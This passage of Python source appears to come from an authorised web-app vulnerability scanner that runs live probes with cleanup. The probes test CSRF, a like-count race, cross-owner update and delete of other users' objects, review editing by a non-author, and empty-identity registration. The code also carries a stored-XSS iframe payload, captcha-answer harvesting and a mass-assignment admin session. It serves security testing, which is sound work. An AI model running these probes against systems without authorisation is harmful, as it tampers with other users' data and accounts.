                f"GET profile (canary absent) -> HTTP {pre_status}\n"
                f"POST profile username=canary, cross-origin "
                f"Referer, cookie only -> HTTP {post_status}\n"
                f"GET profile -> HTTP {get_status} (canary "
                "present)\n"
                f"restore username -> HTTP {restore_status}"),
            url=profile_url,
            remediation="Require an unpredictable CSRF token (or "
                        "SameSite=Lax/Strict session cookies plus "
                        "Origin/Referer validation) on state-"
                        "changing form endpoints.",
            cwe="CWE-352", check_id="profile_form_csrf",
            validator="profile_csrf_canary_readback",
            request={"method": "POST", "url": profile_url,
                     "identity": "disposable identity A (cookie)",
                     "referer": "https://example.invalid/"},
            response={"pre_status": pre_status,
                      "post_status": post_status,
                      "readback_status": get_status,
                      "restore_status": restore_status},
            delta="cross-origin form POST changed username; "
                  "restored")

    # -- residue ledger helpers (Wave44 discipline, Wave46 audit) -----
    def _ledger_residue(self, kind, object_id, outcome,
                        attempts=None, verified=False):
        """Append one residue-ledger entry (uniform schema)."""
        entry = {"kind": kind, "object_id": object_id,
                 "outcome": outcome,
                 "attempts": list(attempts or []),
                 "verified": bool(verified)}
        self._residue_ledger.append(entry)
        return entry

    async def _cleanup_canary_review(
            self, session, *, collection_url, reviews_url, review_id,
            markers, owner_headers, read_headers=None):
        """Delete a scanner-created canary review, verified.

        A 2xx DELETE is only believed when the read-back no longer
        shows a canary marker (fake/soft deletes keep the row);
        when delete is denied or unverified-but-present, the
        message is inerted via an owner PATCH on the collection
        shape. Every outcome is ledgered -- including when the
        calling proof produced no finding. Returns
        (ledger_entry, delete_status, residue_sentence).
        """
        attempts = []
        delete_url = (collection_url.rstrip("/") + "/"
                      + quote(str(review_id), safe=""))
        delete_status, _, _ = await self._req(
            session, "DELETE", delete_url, headers=owner_headers)
        attempts.append({
            "method": "DELETE", "path": urlparse(delete_url).path,
            "actor": "owner", "status": delete_status,
            "action": "delete"})

        async def marker_present():
            status, _, body = await self._req(
                session, "GET", reviews_url,
                headers=read_headers or owner_headers)
            if status != 200:
                return False, False
            return any(m in (body or "") for m in markers), True

        present, readable = await marker_present()
        outcome = verified = None
        if delete_status in (200, 201, 204) and not present:
            outcome, verified = "deleted", readable
        if outcome is None:
            inert = "wr-residue-" + _secrets.token_hex(5)
            patch_status, _, _ = await self._req(
                session, "PATCH", collection_url,
                headers=owner_headers,
                json_body={"id": review_id, "message": inert})
            attempts.append({
                "method": "PATCH",
                "path": urlparse(collection_url).path,
                "actor": "owner", "status": patch_status,
                "action": "update_inert"})
            present, readable = await marker_present()
            if patch_status in (200, 201, 204) and not present:
                outcome, verified = "inerted", readable
            else:
                outcome, verified = "residue_remains", False
        entry = self._ledger_residue(
            "canary_review", review_id, outcome, attempts, verified)
        sentence = {
            "deleted": "canary review deleted",
            "inerted": ("canary review could not be deleted "
                        f"(HTTP {delete_status}); its message was "
                        "inerted instead (row may remain)"),
            "residue_remains": (
                "canary review remains (delete denied, HTTP "
                f"{delete_status}; inert update also failed)"),
        }[outcome]
        return entry, delete_status, sentence

    # -- proof: review like repeat (no deduplication) -----------------
    async def _check_review_like_repeat(self, session, endpoints,
                                        ident_a) -> None:
        """Same identity likes its own disposable review repeatedly.

        Repeat-action integrity: a like/vote endpoint must count
        each identity once. A concurrent burst of likes from one
        identity must not raise the count by more than one
        (check-then-increment race). The canary review is
        deleted afterwards when a delete sibling answers; residue
        is reported in the finding when it does not.
        """
        reviews_template = like_ep = catalog_ep = None
        for ep in endpoints:
            segs = [x.lower() for x in ep.path.split("/") if x]
            if not segs:
                continue
            if ep.method == "GET" and ep.path.count("{") == 1 and \
                    segs[-1] in ("reviews", "comments"):
                reviews_template = reviews_template or ep
            if ep.method == "POST" and "{" not in ep.path and \
                    segs[-1] in ("reviews", "comments"):
                like_ep = like_ep or ep
            if ep.method == "GET" and "{" not in ep.path and \
                    any(x in _CATALOG_SEGMENTS for x in segs):
                catalog_ep = catalog_ep or ep
        if reviews_template is None or like_ep is None:
            return
        auth = self._auth_headers(ident_a)
        product_id = 1
        if catalog_ep is not None:
            status, _, body = await self._req(
                session, "GET", catalog_ep.url, headers=auth)
            items = _record_list(body) if status == 200 else None
            observed = next((i.get("id") for i in (items or [])
                             if isinstance(i, dict)
                             and i.get("id") is not None), None)
            if observed is not None:
                product_id = observed
        reviews_url = re.sub(r"\{[^}]+\}",
                             quote(str(product_id), safe=""),
                             reviews_template.url, count=1)
        canary = "wr-like-" + _secrets.token_hex(6)
        email = ident_a.get("email") or ident_a.get("username") or ""
        create_status, _, _ = await self._req(
            session, "PUT", reviews_url, headers=auth,
            json_body={"message": canary, "author": email})
        if create_status not in (200, 201, 204):
            return

        async def read_review():
            status, _, body = await self._req(
                session, "GET", reviews_url, headers=auth)
            if status != 200:
                return None
            for rec in _record_list(body) or []:
                if isinstance(rec, dict) and \
                        canary in str(rec.get("message") or ""):
                    return rec
            return None

        review = await read_review()
        if not review or review.get("_id") is None and \
                review.get("id") is None:
            # Created (2xx) but id unreadable: ledger the residue
            # instead of abandoning it silently; never guess an id
            # (an observed review must never be touched).
            self._ledger_residue("canary_review", None,
                                 "created_id_unknown")
            return
        review_id = review.get("_id", review.get("id"))
        baseline = review.get("likesCount", review.get("likes", 0))
        baseline = baseline if isinstance(baseline, (int, float)) else 0
        # Concurrent burst: sequential repeats may be deduplicated
        # while the check-then-increment race is not (classic
        # timing/race integrity flaw). One bounded burst.
        async def _like():
            status, _, _ = await self._req(
                session, "POST", like_ep.url, headers=auth,
                json_body={"id": review_id})
            return status
        like_statuses = list(await asyncio.gather(
            *[_like() for _ in range(8)]))
        after = await read_review() or {}
        final = after.get("likesCount", after.get("likes", 0))
        final = final if isinstance(final, (int, float)) else 0
        liked_by = after.get("likedBy") or []
        own_likes = sum(1 for x in liked_by if str(x) == str(email))
        delta = final - baseline
        # Cleanup + ledger even when the proof is silent: no
        # finding must not mean unreported residue.
        residue_entry, delete_status, residue = \
            await self._cleanup_canary_review(
                session, collection_url=like_ep.url,
                reviews_url=reviews_url, review_id=review_id,
                markers=(canary,), owner_headers=auth)
        if delta < 3 and own_likes < 3:
            return
        self._proof_finding(
            title=f"Review like repeat not deduplicated: "
                  f"{like_ep.path}",
            description=(
                f"One disposable identity liked its own canary "
                f"review 8 times concurrently via POST {like_ep.path}; the "
                f"like count rose by {int(delta)} (own identity "
                f"recorded {own_likes} times), proving likes are "
                f"not deduplicated per identity. Cleanup: "
                f"{residue}."),
            evidence=(
                f"PUT reviews (canary) -> HTTP {create_status}\n"
                f"baseline likes -> {int(baseline)}\n"
                f"POST like x8 concurrent same identity -> HTTP "
                f"{like_statuses}\n"
                f"read-back likes -> {int(final)}, own entries "
                f"{own_likes}\n"
                f"DELETE canary review -> HTTP {delete_status}\n"
                + self._residue_evidence(residue_entry)),
            url=like_ep.url,
            remediation="Deduplicate likes/votes per authenticated "
                        "identity server-side (unique constraint "
                        "on review+user).",
            cwe="CWE-841", check_id="review_like_repeat",
            validator="review_like_repeat_readback",
            request={"method": "POST", "url": like_ep.url,
                     "identity": "disposable identity A",
                     "repeats": 8},
            response={"create_status": create_status,
                      "like_statuses": like_statuses,
                      "baseline_likes": int(baseline),
                      "final_likes": int(final),
                      "own_likes": own_likes,
                      "cleanup_status": delete_status,
                      "residue": residue_entry},
            delta=f"like count +{int(delta)} from one identity; "
                  f"{residue}")

    # -- proof: cross-owner update/delete of owned objects ------------
    async def _check_owned_object_mutation(self, session, endpoints,
                                           ident_a, ident_b) -> None:
        """Identity A must not update/delete identity B's objects.

        Owned-resource collections (address/card/feedback/complaint/
        recycle shapes) are probed with a disposable canary object
        created by B: A attempts a PUT update with a mutated canary
        field and a DELETE, each verified by read-back (collection
        list as A and B). Controls: B's list shows the canary after
        creation; A's pre-probe list is recorded. Cleanup when A's
        delete was correctly denied (or fake-succeeded) goes
        through the Wave44 bounded alternatives -- delete as
        owner/manufactured-admin, update-to-inert, soft-delete --
        verified against B's list read-back, and every outcome
        (including a created object whose id cannot be read back)
        is ledgered, never silent.
        """
        shapes = (
            (("addresss", "addresses", "address"),
             lambda c: {"fullName": c, "mobileNum": 1234567890,
                        "zipCode": "12345",
                        "streetAddress": "1 Canary St", "city": c,
                        "state": "CT", "country": "Canaryland"},
             "city"),
            (("cards", "card"),
             lambda c: {"fullName": c,
                        "cardNum": 4111111111111111,
                        "expMonth": 12, "expYear": 2099},
             "fullName"),
            (("feedbacks", "feedback"),
             lambda c: {"comment": c, "rating": 5},
             "comment"),
            (("complaints", "complaint"),
             lambda c: {"message": c},
             "message"),
            (("recycles", "recycle"),
             lambda c: {"quantity": 1, "address": c,
                        "isPickup": True, "date": "2099-01-01"},
             "address"),
        )
        captcha_ep = None
        collections = []
        seen_paths = set()
        for ep in endpoints:
            segs = [x.lower() for x in ep.path.split("/") if x]
            if ep.method == "GET" and "captcha" in segs:
                captcha_ep = captcha_ep or ep
            if "{" in ep.path or not segs:
                continue
            for names, make, field in shapes:
                if segs[-1] in names and ep.method in ("POST", "GET"):
                    key = ep.path.rstrip("/")
                    if key not in seen_paths:
                        seen_paths.add(key)
                        collections.append((ep, names, make, field))
                    break
        order = {names[0]: i for i, (names, _m, _f)
                 in enumerate(shapes)}
        collections.sort(key=lambda t: order.get(t[1][0], 99))
        auth_a = self._auth_headers(ident_a)
        auth_b = self._auth_headers(ident_b)

        async def captcha_fields():
            if captcha_ep is None:
                return {}
            status, _, body = await self._req(
                session, "GET", captcha_ep.url, headers=auth_b)
            if status != 200:
                return {}
            try:
                data = json.loads(body)
            except ValueError:
                return {}
            if isinstance(data, dict) and \
                    isinstance(data.get("data"), dict):
                data = data["data"]
            if not isinstance(data, dict):
                return {}
            by_lower = {k.lower(): data[k] for k in data}
            cid = next((by_lower[k] for k in
                        ("captchaid", "captcha_id", "id")
                        if k in by_lower), None)
            answer = next((str(by_lower[k]) for k in
                           ("answer", "solution", "captcha")
                           if isinstance(by_lower.get(k), (str, int))),
                          None)
            if cid is None or answer is None:
                return {}
            return {"captchaId": cid, "captcha": answer}

        for ep, names, make, field in collections[:4]:
            canary = "wr-owned-" + _secrets.token_hex(6)
            canary2 = "wr-owned-edited-" + _secrets.token_hex(6)
            payload = make(canary)
            if names[0] == "feedbacks":
                payload.update(await captcha_fields())
            create_status, _, create_body = await self._req(
                session, "POST", ep.url, headers=auth_b,
                json_body=payload)
            if create_status not in (200, 201, 204):
                continue
            obj_id = None
            try:
                created = json.loads(create_body)
                rec = created.get("data") if isinstance(
                    created, dict) else None
                if isinstance(rec, dict):
                    obj_id = rec.get("id", rec.get("_id"))
            except ValueError:
                pass

            async def list_body(headers):
                status, _, body = await self._req(
                    session, "GET", ep.url, headers=headers)
                return status, body

            if obj_id is None:
                _st, body_b = await list_body(auth_b)
                for rec in _record_list(body_b) or []:
                    if isinstance(rec, dict) and canary in \
                            json.dumps(rec):
                        obj_id = rec.get("id", rec.get("_id"))
                        break
            if obj_id is None:
                # Created (2xx) but id unreadable: ledger it;
                # never guess an id and touch an observed object.
                self._ledger_residue(f"owned_object_{names[0]}",
                                     None, "created_id_unknown")
                continue
            item_url = ep.url.rstrip("/") + "/" + quote(
                str(obj_id), safe="")
            _pre_status, pre_a = await list_body(auth_a)
            a_saw_before = canary in pre_a
            mutated = make(canary)
            mutated[field] = canary2
            put_status, _, put_body = await self._req(
                session, "PUT", item_url, headers=auth_a,
                json_body=mutated)
            _st, after_a = await list_body(auth_a)
            _st, after_b = await list_body(auth_b)
            updated = put_status in (200, 201, 204) and (
                canary2 in put_body or canary2 in after_a
                or canary2 in after_b)
            if updated:
                self._proof_finding(
                    title=f"Cross-owner update of owned object: "
                          f"{ep.path}",
                    description=(
                        f"Identity B created a disposable canary "
                        f"object in {ep.path}; identity A (a "
                        f"different disposable account) updated it "
                        f"via PUT {ep.path}{{id}} and the mutated "
                        "canary field persisted in read-back"
                        + (" although A's pre-probe list did not "
                           "contain the object." if not a_saw_before
                           else ".")
                        + " Object-level authorization on update "
                          "is missing."),
                    evidence=(
                        f"POST {ep.path} as B -> HTTP "
                        f"{create_status} (canary object)\n"
                        f"GET {ep.path} as A before -> canary "
                        f"{'present' if a_saw_before else 'absent'}\n"
                        f"PUT {ep.path}{{id}} as A -> HTTP "
                        f"{put_status}\n"
                        "read-back -> mutated canary present"),
                    url=item_url,
                    remediation="Authorize object ownership "
                                "server-side on every update; "
                                "return 403/404 for non-owners.",
                    cwe="CWE-639", check_id="owned_object_update",
                    validator="owned_object_mutation_readback",
                    request={"method": "PUT", "url": item_url,
                             "identity": "Identity A (non-owner)"},
                    response={"create_status": create_status,
                              "put_status": put_status,
                              "a_saw_before": a_saw_before},
                    delta="non-owner update persisted canary "
                          "mutation")
            delete_status, _, _ = await self._req(
                session, "DELETE", item_url, headers=auth_a)
            _st, final_a = await list_body(auth_a)
            _st, final_b = await list_body(auth_b)
            gone = canary not in final_a and canary not in final_b \
                and canary2 not in final_a \
                and canary2 not in final_b
            if delete_status in (200, 201, 204) and gone:
                self._proof_finding(
                    title=f"Cross-owner delete of owned object: "
                          f"{ep.path}",
                    description=(
                        f"Identity B created a disposable canary "
                        f"object in {ep.path}; identity A deleted "
                        f"it via DELETE {ep.path}{{id}} and the "
                        "canary was absent from both identities' "
                        "read-backs. Object-level authorization "
                        "on delete is missing; any authenticated "
                        "user can destroy other users' objects."),
                    evidence=(
                        f"POST {ep.path} as B -> HTTP "
                        f"{create_status} (canary object)\n"
                        f"DELETE {ep.path}{{id}} as A -> HTTP "
                        f"{delete_status}\n"
                        "read-back as A and B -> canary absent"),
                    url=item_url,
                    remediation="Authorize object ownership "
                                "server-side on every delete; "
                                "return 403/404 for non-owners.",
                    cwe="CWE-639", check_id="owned_object_delete",
                    validator="owned_object_mutation_readback",
                    request={"method": "DELETE", "url": item_url,
                             "identity": "Identity A (non-owner)"},
                    response={"create_status": create_status,
                              "delete_status": delete_status},
                    delta="non-owner delete removed canary object")
                self._ledger_residue(
                    f"owned_object_{names[0]}", obj_id, "deleted",
                    attempts=[{"method": "DELETE",
                               "path": urlparse(item_url).path,
                               "actor": "non-owner",
                               "status": delete_status,
                               "action": "delete_probe"}],
                    verified=True)
                continue
            # Cleanup as the owner via the bounded alternatives
            # (delete owner/manufactured-admin, update-to-inert,
            # soft-delete), verified against the owner's list: a
            # 2xx delete that keeps the canary row is not cleanup.
            marker = canary2 if updated else canary
            entry = await self._cleanup_disposable(
                session, kind=f"owned_object_{names[0]}",
                object_id=obj_id, canary=marker,
                collection_url=ep.url, owner_headers=auth_b,
                inert_payload=make(
                    "wr-residue-" + _secrets.token_hex(5)),
                verify_url=ep.url, harmful_marker=marker)
            entry["attempts"].insert(0, {
                "method": "DELETE",
                "path": urlparse(item_url).path,
                "actor": "non-owner", "status": delete_status,
                "action": "delete_probe"})

    # -- proof: review edit ownership ----------------------------------
    async def _check_review_edit_ownership(self, session, endpoints,
                                           ident_a, ident_b) -> None:
        """Identity A must not edit identity B's review.

        B posts a disposable canary review; A PATCHes the review
        collection with the review id and a mutated message. The
        mutated canary in read-back proves missing ownership
        checks. The original message is restored; the canary
        review itself is deleted (verified by read-back) when a
        delete sibling answers, inerted via owner PATCH when it
        does not, and ledgered either way.
        """
        reviews_template = collection_ep = catalog_ep = None
        for ep in endpoints:
            segs = [x.lower() for x in ep.path.split("/") if x]
            if not segs:
                continue
            if ep.method == "GET" and ep.path.count("{") == 1 and \
                    segs[-1] in ("reviews", "comments"):
                reviews_template = reviews_template or ep
            if ep.method in ("POST", "PATCH") and "{" not in ep.path \
                    and segs[-1] in ("reviews", "comments"):
                collection_ep = collection_ep or ep
            if ep.method == "GET" and "{" not in ep.path and \
                    any(x in _CATALOG_SEGMENTS for x in segs):
                catalog_ep = catalog_ep or ep
        if reviews_template is None or collection_ep is None:
            return
        auth_a = self._auth_headers(ident_a)
        auth_b = self._auth_headers(ident_b)
        product_id = 1
        if catalog_ep is not None:
            status, _, body = await self._req(
                session, "GET", catalog_ep.url, headers=auth_b)
            items = _record_list(body) if status == 200 else None
            observed = next((i.get("id") for i in (items or [])
                             if isinstance(i, dict)
                             and i.get("id") is not None), None)
            if observed is not None:
                product_id = observed
        reviews_url = re.sub(r"\{[^}]+\}",
                             quote(str(product_id), safe=""),
                             reviews_template.url, count=1)
        canary = "wr-review-" + _secrets.token_hex(6)
        canary2 = "wr-review-edited-" + _secrets.token_hex(6)
        email_b = ident_b.get("email") or ident_b.get("username") or ""
        create_status, _, _ = await self._req(
            session, "PUT", reviews_url, headers=auth_b,
            json_body={"message": canary, "author": email_b})
        if create_status not in (200, 201, 204):
            return

        async def read_message():
            status, _, body = await self._req(
                session, "GET", reviews_url, headers=auth_a)
            if status != 200:
                return None, None
            for rec in _record_list(body) or []:
                if isinstance(rec, dict) and (
                        canary in str(rec.get("message") or "")
                        or canary2 in str(rec.get("message") or "")):
                    return rec.get("_id", rec.get("id")), \
                        str(rec.get("message") or "")
            return None, None

        review_id, _msg = await read_message()
        if review_id is None:
            self._ledger_residue("canary_review", None,
                                 "created_id_unknown")
            return
        patch_status, _, _ = await self._req(
            session, "PATCH", collection_ep.url, headers=auth_a,
            json_body={"id": review_id, "message": canary2})
        _rid, after = await read_message()
        edited = patch_status in (200, 201, 204) and \
            after is not None and canary2 in after
        restore_status = 0
        if edited:
            restore_status, _, _ = await self._req(
                session, "PATCH", collection_ep.url, headers=auth_a,
                json_body={"id": review_id, "message": canary})
        residue_entry, delete_status, residue = \
            await self._cleanup_canary_review(
                session, collection_url=collection_ep.url,
                reviews_url=reviews_url, review_id=review_id,
                markers=(canary, canary2), owner_headers=auth_b,
                read_headers=auth_a)
        if not edited:
            return
        self._proof_finding(
            title=f"Review edit by non-author: {collection_ep.path}",
            description=(
                "Identity B posted a disposable canary review; "
                "identity A edited its message via PATCH "
                f"{collection_ep.path} with the review id, and "
                "the mutated canary persisted in read-back. "
                "Review ownership is not checked on edit. "
                f"Restore PATCH -> HTTP {restore_status}; "
                f"cleanup: {residue}."),
            evidence=(
                f"PUT reviews as B -> HTTP {create_status} "
                "(canary review)\n"
                f"PATCH {collection_ep.path} as A -> HTTP "
                f"{patch_status}\n"
                "read-back -> mutated canary present\n"
                f"restore PATCH -> HTTP {restore_status}\n"
                f"DELETE canary review as B -> HTTP "
                f"{delete_status}\n"
                + self._residue_evidence(residue_entry)),
            url=collection_ep.url,
            remediation="Authorize review authorship server-side "
                        "on every edit; return 403/404 for "
                        "non-authors.",
            cwe="CWE-639", check_id="review_edit_ownership",
            validator="review_edit_readback",
            request={"method": "PATCH", "url": collection_ep.url,
                     "identity": "Identity A (non-author)"},
            response={"create_status": create_status,
                      "patch_status": patch_status,
                      "restore_status": restore_status,
                      "cleanup_status": delete_status,
                      "residue": residue_entry},
            delta=f"non-author edit persisted; {residue}")

    # -- residue reduction for disposable objects -------------------------
    @property
    def _residue_ledger(self) -> List[Dict[str, Any]]:
        ledger = self.__dict__.get("_residue_ledger_store")
        if ledger is None:
            ledger = self.__dict__["_residue_ledger_store"] = []
        return ledger

    async def _cleanup_disposable(
            self, session, *, kind: str, object_id: Any, canary: str,
            collection_url: str, owner_headers: Dict[str, str],
            inert_payload: Dict[str, Any],
            delete_template_url: str = "",
            update_template_urls: Tuple[Tuple[str, str], ...] = (),
            verify_url: str = "", harmful_marker: str = "",
            max_attempts: int = 8) -> Dict[str, Any]:
        """Reduce residue from one scanner-created disposable object.

        Only objects the scanner created in this run, identified by a
        canary marker the caller verified in the create response or a
        read-back listing, may be passed here; without a canary (or
        without an id) nothing is requested, so observed objects are
        never touched. Alternatives are tried in order, bounded by
        ``max_attempts`` mutating requests: DELETE as owner, DELETE
        as a manufactured-admin session (only when the mass-
        assignment proof legitimately obtained one), update-to-inert
        (rename/deactivate, payload removed) via discovered update
        templates or the inferred REST item sibling, then soft-delete
        flags. Every attempt is ledgered with method/path/actor/
        status; failure is reported as ``residue_remains``, never
        hidden. No checkout/order path is ever used.
        """
        entry: Dict[str, Any] = {
            "kind": kind, "object_id": object_id,
            "outcome": "residue_remains", "attempts": [],
            "verified": False}
        if not canary:
            entry["outcome"] = "skipped_no_canary"
            self._residue_ledger.append(entry)
            return entry
        if object_id is None or not collection_url:
            entry["outcome"] = "skipped_no_id"
            self._residue_ledger.append(entry)
            return entry
        item_url = (collection_url.rstrip("/") + "/"
                    + quote(str(object_id), safe=""))

        def fill(template: str) -> str:
            return re.sub(r"\{[^}]+\}",
                          quote(str(object_id), safe=""),
                          template, count=1)

        delete_url = fill(delete_template_url) if delete_template_url \
            else item_url
        updates = [(m.upper(), fill(u)) for m, u in update_template_urls
                   if m.upper() in ("PUT", "PATCH")]
        if not updates:
            updates = [("PUT", item_url), ("PATCH", item_url)]
        actors: List[Tuple[str, Dict[str, str]]] = [
            ("owner", owner_headers or self._anon_headers())]
        admin_headers = getattr(self, "_manufactured_admin_headers",
                                None)
        if admin_headers and admin_headers.get("Authorization") != \
                actors[0][1].get("Authorization"):
            actors.append(("manufactured_admin", admin_headers))
        soft_payload = {"deleted": True, "isActive": False,
                        "active": False, "enabled": False,
                        "visible": False}
        plan: List[Tuple[str, str, str, Dict[str, str],
                         Optional[Dict[str, Any]], str]] = []
        for actor, headers in actors:
            plan.append(("DELETE", delete_url, actor, headers, None,
                         "deleted"))
        for method, url in updates:
            for actor, headers in actors:
                plan.append((method, url, actor, headers,
                             dict(inert_payload), "inerted"))
        for method, url in updates:
            plan.append((method, url, actors[0][0], actors[0][1],
                         dict(soft_payload), "soft_deleted"))
        seen = set()
        for method, url, actor, headers, payload, outcome in plan:
            key = (method, url, actor,
                   json.dumps(payload, sort_keys=True, default=str))
            if key in seen or len(entry["attempts"]) >= max_attempts:
                continue
            seen.add(key)
            status, _, _ = await self._req(
                session, method, url, headers=headers,
                json_body=payload)
            entry["attempts"].append({
                "method": method, "path": urlparse(url).path,
                "actor": actor, "status": status,
                "action": ("delete" if method == "DELETE" else
                           "soft_delete" if outcome == "soft_deleted"
                           else "update_inert")})
            if status not in (200, 201, 204):
                continue
            if verify_url and harmful_marker:
                v_status, _, v_body = await self._req(
                    session, "GET", verify_url, headers=actors[0][1])
                if v_status == 200 and harmful_marker in (v_body or ""):
                    continue  # still harmful; try the next alternative
                entry["verified"] = v_status == 200
            entry["outcome"] = ("inerted" if outcome == "soft_deleted"
                                else outcome)
            break
        self._residue_ledger.append(entry)
        return entry

    @staticmethod
    def _residue_sentence(entry: Dict[str, Any], noun: str) -> str:
        attempts = ", ".join(
            f"{a['method']} as {a['actor']} -> HTTP {a['status']}"
            for a in entry.get("attempts") or []) or "no attempt"
        if entry.get("outcome") == "deleted":
            return (f"The disposable {noun} was deleted afterwards "
                    f"(residue cleanup: {attempts}).")
        if entry.get("outcome") == "inerted":
            return (f"Delete was denied for the disposable {noun}, "
                    f"so it was updated to an inert state instead "
                    f"(payload removed/renamed/deactivated; residue "
                    f"cleanup: {attempts}). The inert row may remain.")
        return (f"Residue remains: the disposable {noun} could not "
                f"be deleted or inerted (residue cleanup attempted: "
                f"{attempts}).")

    @staticmethod
    def _residue_evidence(entry: Dict[str, Any]) -> str:
        lines = [f"residue cleanup {a['method']} {a['path']} as "
                 f"{a['actor']} -> HTTP {a['status']}"
                 for a in entry.get("attempts") or []]
        lines.append(f"residue outcome: {entry.get('outcome')}")
        return "\n".join(lines)

    async def _cleanup_manufactured_admin(self, session, endpoints,
                                          register) -> None:
        """Clean up the mass-assignment admin account itself, last.

        It is retained during the other proofs only so residue
        cleanup can delete as manufactured admin; it is never
        published to downstream lanes.
        """
        headers = getattr(self, "_manufactured_admin_headers", None)
        admin_id = getattr(self, "_manufactured_admin_id", None)
        marker = getattr(self, "_manufactured_admin_marker", "")
        if not headers:
            return
        self._manufactured_admin_headers = None
        delete_template = ""
        updates = []
        for ep in endpoints:
            segs = [x.lower() for x in ep.path.split("/") if x]
            if ep.path.count("{") != 1 or not any(
                    x in ("users", "accounts", "members", "customers")
                    for x in segs):
                continue
            if ep.method == "DELETE":
                delete_template = delete_template or ep.url
            if ep.method in ("PUT", "PATCH"):
                updates.append((ep.method, ep.url))
        inert_name = "wr-residue-" + _secrets.token_hex(5)
        rotated = "Wr-" + _secrets.token_hex(9) + "!9"
        await self._cleanup_disposable(
            session, kind="manufactured_admin_account",
            object_id=admin_id, canary=marker,
            collection_url=register.url, owner_headers=headers,
            inert_payload={"email": f"{inert_name}@example.invalid",
                           "username": inert_name,
                           "password": rotated,
                           "passwordRepeat": rotated,
                           "isActive": False, "active": False,
                           "role": "customer"},
            delete_template_url=delete_template,
            update_template_urls=tuple(updates))

    # -- proof 5a: registration validation (empty / XSS identity) ------------
    async def _check_registration_validation(self, session, register,
                                             login, endpoints,
                                             ident_a) -> None:
        """Empty-identity and stored-XSS-in-email registration.

        Both accounts are disposable probe accounts; residue cleanup
        (delete owner/manufactured-admin, else update-to-inert, else
        soft-delete flags) runs after proof and is ledgered. Empty
        identity is only claimed when login with the empty identity
        issues a token or the account appears in a user listing;
        XSS identity only when the payload persists unencoded in a
        user listing read-back.
        """
        delete_template = users_ep = None
        update_templates = []
        for ep in endpoints:
            segs = [x.lower() for x in ep.path.split("/") if x]
            if ep.path.count("{") == 1 and any(
                    x in ("users", "accounts", "members", "customers")
                    for x in segs):
                if ep.method == "DELETE":
                    delete_template = delete_template or ep
                if ep.method in ("PUT", "PATCH"):
                    update_templates.append((ep.method, ep.url))
            if ep.method == "GET" and "{" not in ep.path and segs and \
                    segs[-1] in ("users", "accounts", "members",
                                 "customers"):
                users_ep = users_ep or ep
        collection_url = users_ep.url if users_ep is not None \
            else register.url
        auth_a = self._auth_headers(ident_a) if ident_a else \
            self._anon_headers()

        async def list_users():
            # REST sibling inference: the register collection URL
            # often answers GET as the user listing.
            urls = [users_ep.url] if users_ep is not None else []
            if register.url not in urls:
                urls.append(register.url)
            for url in urls:
                for headers in (auth_a, self._anon_headers()):
                    st, _, body = await self._req(
                        session, "GET", url, headers=headers)
                    if st == 200 and _record_list(body):
                        return st, body
            return 0, ""

        async def cleanup_user(user_id, canary, token="",
                               harmful=""):
            inert_name = "wr-residue-" + _secrets.token_hex(5)
            rotated = "Wr-" + _secrets.token_hex(9) + "!9"
            owner = ({**self._anon_headers(), **self._bearer(token)}
                     if token else auth_a)
            return await self._cleanup_disposable(
                session, kind="probe_user", object_id=user_id,
                canary=canary, collection_url=collection_url,
                owner_headers=owner,
                inert_payload={
                    "email": f"{inert_name}@example.invalid",
                    "username": inert_name, "password": rotated,
                    "passwordRepeat": rotated, "isActive": False,
                    "active": False},
                delete_template_url=(delete_template.url
                                     if delete_template else ""),
                update_template_urls=tuple(update_templates),
                verify_url=collection_url if harmful else "",
                harmful_marker=harmful)

        def created_id(resp_body):
            try:
                data = json.loads(resp_body or "{}")
            except ValueError:
                return None
            return _find_key_recursive(data, {"id"})

        # (a) Empty identity. Record pre-existing empty-email ids so
        # cleanup can never touch an observed account that was
        # already there; only a newly created id is disposable.
        _, pre_listing = await list_users()
        pre_empty_ids = {
            str(rec["id"]) for rec in (_record_list(pre_listing) or [])
            if isinstance(rec, dict)
            and str(rec.get("email") or "") == ""
            and rec.get("id") is not None}
        payload = _auth_payload(register.params, "", "", "")
        for key in list(payload):
            payload[key] = ""
        payload.update({"email": "", "username": "", "password": "",
                        "passwordRepeat": ""})
        st, _, resp = await self._req(
            session, "POST", register.url, headers=self._anon_headers(),
            json_body=payload)
        # Some apps return a validation error after persisting the
        # row; the account's existence (empty login / listing) is
        # the proof, not the register status.
        empty_token, _ = await self._login_full(
            session, login, "", "", "")
        uid = created_id(resp) if st in (200, 201, 204) else None
        listed = False
        if uid is None or not empty_token:
            _, listing = await list_users()
            for rec in (_record_list(listing) or []):
                if isinstance(rec, dict) and \
                        str(rec.get("email") or "") == "" and \
                        rec.get("id") is not None and \
                        str(rec["id"]) not in pre_empty_ids:
                    uid = uid if uid is not None else rec["id"]
                    listed = True
        if uid is not None and str(uid) in pre_empty_ids:
            uid = None
        if empty_token or listed:
            residue = await cleanup_user(
                uid, f"empty-identity-probe-{uid}", empty_token)
            cleanup = next((a["status"] for a in residue["attempts"]
                            if a["method"] == "DELETE"), 0)
            self._proof_finding(
                title=f"Empty identity registration accepted: "
                      f"{register.path}",
                description=(
                    f"POST {register.path} created an account with "
                    "an empty email/username and empty password; "
                    + ("login with the empty identity issued a "
                       "token. " if empty_token else
                       "the empty-email account appears in the "
                       "user listing. ")
                    + "Server-side registration validation is "
                      "missing (client-side checks only). "
                    + self._residue_sentence(residue, "probe account")),
                evidence=(
                    f"POST {register.path} empty identity -> "
                    f"HTTP {st}\n"
                    f"login empty identity -> "
                    f"{'token issued' if empty_token else 'no token'}"
                    "\n" + self._residue_evidence(residue)),
                url=register.url,
                remediation="Validate identity fields server-side: "
                            "non-empty, well-formed email and a "
                            "minimum password policy.",
                cwe="CWE-20", check_id="registration_empty_identity",
                validator="empty_registration_login_or_listing",
                request={"method": "POST", "url": register.url,
                         "identity": "empty"},
                response={"register_status": st,
                          "empty_login_token": bool(empty_token),
                          "listed": listed,
                          "cleanup_status": cleanup,
                          "residue": residue},
                delta="empty-identity account created and usable/"
                      "listed; residue cleanup ledgered",
                severity=Severity.MEDIUM)
        elif uid is not None:
            # Created (id returned, not pre-existing) but neither
            # login nor listing proved it: no finding, yet the
            # probe account exists -- clean it up and ledger it
            # instead of abandoning it silently.
            await cleanup_user(
                uid, f"empty-identity-probe-{uid}", empty_token)
        elif st in (200, 201, 204):
            self._ledger_residue("probe_user", None,
                                 "created_id_unknown")

        # (b) Stored-XSS payload in the email identity field.
        canary = _secrets.token_hex(5)
        payload_email = ('<iframe src="javascript:alert(`xss`)">'
                         f"wr{canary}@example.invalid")
        password = "Wr-Xss-" + _secrets.token_hex(6) + "!9"
        payload = _auth_payload(register.params, f"wr{canary}",
